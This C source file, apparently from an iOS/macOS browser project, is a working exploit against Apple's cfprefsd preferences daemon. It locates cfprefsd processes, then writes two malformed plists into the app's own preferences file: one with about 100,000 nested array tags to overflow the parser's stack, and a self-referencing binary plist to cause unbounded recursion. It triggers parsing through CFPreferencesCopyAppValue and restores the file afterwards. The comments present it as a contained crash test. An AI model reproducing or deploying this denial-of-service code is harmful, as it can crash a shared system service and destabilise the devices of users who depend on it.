//
//  prefs_crash.c
//  SosliBrowser — cfprefsd crash test
//
//  Strategy: cfprefsd parses plist files lazily when a domain is first
//  requested. We write a malicious plist into OUR OWN container (our
//  bundle-id domain — never a system path), trigger the parse via the
//  legal CFPreferencesCopyAppValue API, and restore the original file
//  immediately. Hard dispatch timers guarantee cleanup even if we hang.
//
//  Vector 1: ~100k nested <array> tags -> stack overflow in CFXMLParser
//  Vector 2: circular binary plist -> unbounded recursion (fallback)
//

#include "prefs_crash.h"
#include <CoreFoundation/CoreFoundation.h>
#include <dispatch/dispatch.h>
#include <string.h>
#include <stdlib.h>
#include <stdio.h>
#include <errno.h>
#include <unistd.h>
#include <sys/sysctl.h>

// libproc.h is macOS-only; the functions live in libproc.dylib on iOS too.
extern int proc_listallpids(void *buffer, int buffersize);
extern int proc_pidpath(int pid, void *buffer, uint32_t buffersize);

#define SOSLI_MAX_PIDS 8
#define SOSLI_PROC_PATH_MAX (4 * 4 * 1024) // 16 KB, same as PROC_PIDPATHINFO_MAXSIZE

// ---------------------------------------------------------------------------
// PID snapshot (sysctl primary, proc_listallpids fallback, errors reported)
// ---------------------------------------------------------------------------

static int g_pids[SOSLI_MAX_PIDS];
static int g_pid_count = 0;
static char g_status[256] = "not snapshotted yet";

const int *prefs_crash_snapshot_pids(void) {
    g_pid_count = 0;

    // --- Primary: sysctl(KERN_PROC_ALL) ---
    int mib[4] = { CTL_KERN, KERN_PROC, KERN_PROC_ALL, 0 };
    size_t len = 0;
    if (sysctl(mib, 4, NULL, &len, NULL, 0) == 0 && len > 0) {
        struct kinfo_proc *procs = malloc(len);
        if (procs) {
            if (sysctl(mib, 4, procs, &len, NULL, 0) == 0) {
                int n = (int)(len / sizeof(struct kinfo_proc));
                for (int i = 0; i < n && g_pid_count < SOSLI_MAX_PIDS; i++) {
                    if (strcmp(procs[i].kp_proc.p_comm, "cfprefsd") == 0) {
                        g_pids[g_pid_count++] = procs[i].kp_proc.p_pid;
                    }
                }
                snprintf(g_status, sizeof(g_status),
                         "sysctl ok: %d procs listed, %d cfprefsd found",
                         n, g_pid_count);
                free(procs);
                return g_pids;
            }
            snprintf(g_status, sizeof(g_status),
                     "sysctl data failed errno=%d", errno);
            free(procs);
        } else {
            snprintf(g_status, sizeof(g_status), "sysctl malloc failed");
        }
    } else {
        snprintf(g_status, sizeof(g_status),
                 "sysctl size query failed errno=%d", errno);
    }

    // --- Fallback: proc_listallpids + proc_pidpath ---
    // proc_listallpids returns BYTES filled.
    pid_t all[2048];
    int bytes = proc_listallpids(all, (int)sizeof(all));
    if (bytes <= 0) {
        char tmp[64];
        snprintf(tmp, sizeof(tmp), "; proc_listallpids failed (%d)", bytes);
        strncat(g_status, tmp, sizeof(g_status) - strlen(g_status) - 1);
        return g_pids;
    }

    int count = bytes / (int)sizeof(pid_t);
    int pathOK = 0, pathFail = 0;
    for (int i = 0; i < count && g_pid_count < SOSLI_MAX_PIDS; i++) {
        char path[SOSLI_PROC_PATH_MAX];
        if (proc_pidpath(all[i], path, sizeof(path)) <= 0) {
            pathFail++;
            continue;
        }
        pathOK++;
        const char *base = strrchr(path, '/');
        base = base ? base + 1 : path;
        if (strcmp(base, "cfprefsd") == 0) {
            g_pids[g_pid_count++] = all[i];
        }
    }

    char tmp[128];
    snprintf(tmp, sizeof(tmp),
             "; fallback: %d pids, %d paths ok, %d denied, %d cfprefsd found",
             count, pathOK, pathFail, g_pid_count);
    strncat(g_status, tmp, sizeof(g_status) - strlen(g_status) - 1);
    return g_pids;
}

int prefs_crash_pid_count(void) {
    return g_pid_count;
}

const char *prefs_crash_snapshot_status(void) {
    return g_status;
}

// ---------------------------------------------------------------------------
// Malicious plist vectors
// ---------------------------------------------------------------------------

// Vector 1: deeply nested XML arrays (streamed, no memory blowup).
static int write_nested_xml(const char *path, int depth) {
    FILE *f = fopen(path, "w");
    if (!f) return 0;
    fputs("<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
          "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
          "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
          "<plist version=\"1.0\">\n<dict><key>k</key>\n", f);
    for (int i = 0; i < depth; i++) fputs("<array>\n", f);
    fputs("<string>x</string>\n", f);
    for (int i = 0; i < depth; i++) fputs("</array>\n", f);
    fputs("</dict>\n</plist>\n", f);
    fclose(f);
    return 1;
}

// Vector 2: circular binary plist — an array whose single element offset
// points back at the array object itself. Parser recurses forever.
static int write_circular_bplist(const char *path) {
    // bplist00 header
    unsigned char hdr[] = "bplist00";
    // Layout: [hdr 8][obj0: array(0xA1, count=1, ref=0)][obj1: null(0x00)]
    //         [offset table: off0=8, off1=9][trailer 32]
    unsigned char body[12];
    memcpy(body, hdr, 8);
    body[8]  = 0xA1;  // array, inline count = 1
    body[9]  = 0x00;  // element 0 -> object index 0 (itself: circular)
    body[10] = 0x00;  // object 1: null (unused, keeps numObjects=2)
    body[11] = 0x08;  // offset table entry 0: object 0 at byte 8

    unsigned char rest[1 + 32];
    rest[0] = 0x09;   // offset table entry 1: object 1 at byte 9
    // trailer
    memset(rest + 1, 0, 6);       // unused
    rest[7]  = 1;                 // offsetIntSize
    rest[8]  = 1;                 // objectRefSize
    // numObjects = 2 (big endian 8 bytes)
    rest[9] = 0; rest[10] = 0; rest[11] = 0; rest[12] = 0;
    rest[13] = 0; rest[14] = 0; rest[15] = 0; rest[16] = 2;
    // topObject = 0
    rest[17] = 0; rest[18] = 0; rest[19] = 0; rest[20] = 0;
    rest[21] = 0; rest[22] = 0; rest[23] = 0; rest[24] = 0;
    // offsetTableOffset = 10 (header 8 + objs 2 bytes)
    rest[25] = 0; rest[26] = 0; rest[27] = 0; rest[28] = 0;
    rest[29] = 0; rest[30] = 0; rest[31] = 0; rest[32] = 10;

    FILE *f = fopen(path, "wb");
    if (!f) return 0;
    fwrite(body, 1, 12, f);
    fwrite(rest, 1, 33, f);
    fclose(f);
    return 1;
}

// ---------------------------------------------------------------------------
// Trigger + restore (single C function, no Swift in between)
// ---------------------------------------------------------------------------

static char g_target_path[1024];
static unsigned char *g_backup = NULL;
static size_t g_backup_len = 0;
static int g_had_original = 0;
static int g_malicious_armed = 0;

static void restore_original(void) {
    if (!g_malicious_armed) return;
    g_malicious_armed = 0;

    if (g_had_original && g_backup) {
        FILE *f = fopen(g_target_path, "wb");
        if (f) {
            fwrite(g_backup, 1, g_backup_len, f);
            fclose(f);
        }
    } else {
        unlink(g_target_path);
    }
}

static void arm_cleanup_timers(void) {
    // Hard safety: delete/restore at 1s and 3s no matter what.
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1 * NSEC_PER_SEC)),
                   dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
        restore_original();
    });
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(3 * NSEC_PER_SEC)),
                   dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
        restore_original();
    });
}

const char *prefs_crash_run(void) {
    // Target: our OWN container's preferences file (bundle-id domain).
    // Never a system path — worst case we break our own defaults.
    const char *bundle_id = NULL;
    CFStringRef bid = CFBundleGetIdentifier(CFBundleGetMainBundle());
    if (bid) {
        static char bid_buf[512];
        if (CFStringGetCString(bid, bid_buf, sizeof(bid_buf), kCFStringEncodingUTF8)) {
            bundle_id = bid_buf;
        }
    }
    if (!bundle_id) return "SKIP: no bundle id";

    const char *prefs_dir = getenv("HOME");
    if (!prefs_dir) return "SKIP: no HOME";
    snprintf(g_target_path, sizeof(g_target_path),
             "%s/Library/Preferences/%s.plist", prefs_dir, bundle_id);

    // Backup original (may not exist yet)
    g_had_original = 0;
    g_backup_len = 0;
    free(g_backup); g_backup = NULL;

    FILE *rf = fopen(g_target_path, "rb");
    if (rf) {
        fseek(rf, 0, SEEK_END);
        long sz = ftell(rf);
        fseek(rf, 0, SEEK_SET);
        if (sz > 0) {
            g_backup = malloc((size_t)sz);
            if (g_backup) {
                g_backup_len = fread(g_backup, 1, (size_t)sz, rf);
                g_had_original = 1;
            }
        }
        fclose(rf);
    }

    // Arm hard cleanup timers BEFORE writing the malicious file.
    arm_cleanup_timers();

    // --- Vector 1: nested XML ---
    if (write_nested_xml(g_target_path, 100000)) {
        g_malicious_armed = 1;
        // Trigger: cfprefsd parses our domain lazily on first request.
        CFPreferencesCopyAppValue(CFSTR("x"), bid);
        restore_original();
        return "V1 nested-XML triggered + restored";
    }

    // --- Vector 2: circular bplist (fallback) ---
    if (write_circular_bplist(g_target_path)) {
        g_malicious_armed = 1;
        CFPreferencesCopyAppValue(CFSTR("x"), bid);
        restore_original();
        return "V2 circular-bplist triggered + restored";
    }

    return "SKIP: could not write malicious file";
}
